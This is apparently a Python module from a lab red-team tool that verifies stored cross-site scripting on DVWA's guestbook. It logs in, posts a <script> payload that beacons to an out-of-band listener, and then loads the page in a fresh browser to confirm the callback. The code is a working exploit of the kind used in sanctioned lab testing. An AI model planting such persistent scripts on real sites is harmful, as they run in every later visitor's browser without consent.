"""Stored XSS on DVWA's guestbook (standalone addition; not wired into the planner's registry).

A genuinely different claim from `xss_reflected.py`'s and `xss_callback.py`'s: not "did this one
request's response carry an unescaped marker", but "does a payload submitted once keep running
every time ANYONE loads the page later" -- real persistence, not just a single echo. Proven the
same way `xss_callback.py` proves execution (a real browser, a real OOB listener hit), but in
two phases instead of one: submit the payload through a plain HTTP POST, then load the page
fresh in a browser that never submitted anything, the same shape a second visitor's browser
would see.

Confirmed by hand before writing this module (logged in, security=low):

    POST /vulnerabilities/xss_s/  txtName=probe  mtxMessage=<script>/*marker*/alert(1)</script>
    GET  /vulnerabilities/xss_s/  (fresh request, after the POST)
    -> "<div id=\"guestbook_comments\">Name: probe<br />Message:
        <script>/*marker*/alert(1)</script><br /></div>" -- stored and echoed back unescaped.

Needs a logged-in DVWA session to submit (the guestbook form itself needs no auth on this
image, but reaching it through the scope guard's lab-only address does), so `run()` creates its
own `HttpTool` for that phase, then seeds the browser's cookie jar from it before the visit --
the exact `cookies` mechanism `xss_callback.py`'s `run()` already added for this same "needs a
login first" case. The browser never submits anything itself; it only ever loads the already-
stored page, same as any later, independent visitor would.
"""

from red.adapters.browser import BrowserTool
from red.adapters.http import HttpTool
from red.domains.web import dvwa_auth
from red.lab import OOB_LISTENER
from red.net.record import FlowLog
from red.scope import ScopeGuard
from red.verify.export_gate import keep
from red.verify.oracle import Candidate, Proof, Verdict, VerifiedFinding
from red.verify.oracles.oob import OobCallbackOracle, new_token

DVWA_INTERNAL = "http://172.30.0.60"
XSS_S_PATH = "/vulnerabilities/xss_s/"
# DVWA re-renders the stored comment on every load; no extra client-side delay is needed for
# the stored <script> tag to run, but a short dwell keeps this in line with the other browser
# checks here, which all give the page a moment to settle before checking the listener.
RENDER_WAIT_MS = 1000


def _beacon_js(listener: str, token: str) -> str:
    return f"new Image().src='{listener.rstrip('/')}/xss/{token}'"


def build_guestbook_entry(listener: str, token: str, *, name: str = "triad-red") -> tuple[dict, str]:
    """The stored payload: a real `<script>` tag (DVWA's guestbook renders the message with no
    encoding at all, confirmed above, so this does not need an `onerror` trick like the
    reflected/DOM payloads do)."""
    payload = f"<script>{_beacon_js(listener, token)}</script>"
    return {"txtName": name, "mtxMessage": payload, "btnSign": "Sign Guestbook"}, payload


def _submit(http: HttpTool, base_url: str, fields: dict) -> None:
    http.request("POST", base_url.rstrip("/") + XSS_S_PATH, data=fields)


def _cookies_for_browser(http: HttpTool, base_url: str) -> list[dict]:
    """Playwright's own `add_cookies()` shape -- the same mechanism `xss_callback.py`'s
    `cookies` parameter already documents, just built here instead of by the caller."""
    return [
        {"name": name, "value": value, "url": base_url}
        for name, value in http._client.cookies.items()  # noqa: SLF001 - no public API needed beyond this
    ]


def _candidate(url: str) -> Candidate:
    return Candidate(
        domain="web_session",
        title="Stored XSS in the guestbook message persists and runs on later page loads",
        cwe_id="CWE-79",
        stride_category="Tampering",
        mitre_technique_id="T1059",
        target=url,
        severity="high",
    )


async def run(
    run_id: str, *, base_url: str = DVWA_INTERNAL, listener: str = OOB_LISTENER,
    guard: ScopeGuard | None = None, flows: FlowLog | None = None, token: str | None = None,
) -> VerifiedFinding | None:
    """Submit once over plain HTTP, then load the page fresh in a browser and check the
    listener. Returns INCONCLUSIVE, not a guess, if login itself fails -- there is then nothing
    to submit, the same honest-failure shape `session.py`'s `run()` uses."""
    url = base_url.rstrip("/") + XSS_S_PATH
    candidate = _candidate(url)
    token = token or new_token()
    fields, payload = build_guestbook_entry(listener, token)

    with HttpTool(run_id, guard=guard, flows=flows) as http:
        if not dvwa_auth.login_and_set_security_low(http, base_url):
            proof = Proof("oob_callback", "a working DVWA login", "login or security-level change failed")
            return keep(candidate, Verdict.INCONCLUSIVE, proof)
        _submit(http, base_url, fields)
        cookies = _cookies_for_browser(http, base_url)

    async with BrowserTool(run_id, guard=guard, flows=flows) as browser:
        if cookies:
            await browser._context.add_cookies(cookies)  # noqa: SLF001 - no public API needed beyond this
        await browser.visit(url, wait_ms=RENDER_WAIT_MS)

    with HttpTool(run_id, guard=guard, flows=flows) as http:
        verdict, proof = OobCallbackOracle(
            http, token, listener=listener,
            requests=[
                {"method": "POST", "path": XSS_S_PATH, "note": f"mtxMessage={payload}"},
                {"method": "GET", "path": XSS_S_PATH, "note": "fresh load, after the submit"},
            ],
        ).judge()
    return keep(candidate, verdict, proof)
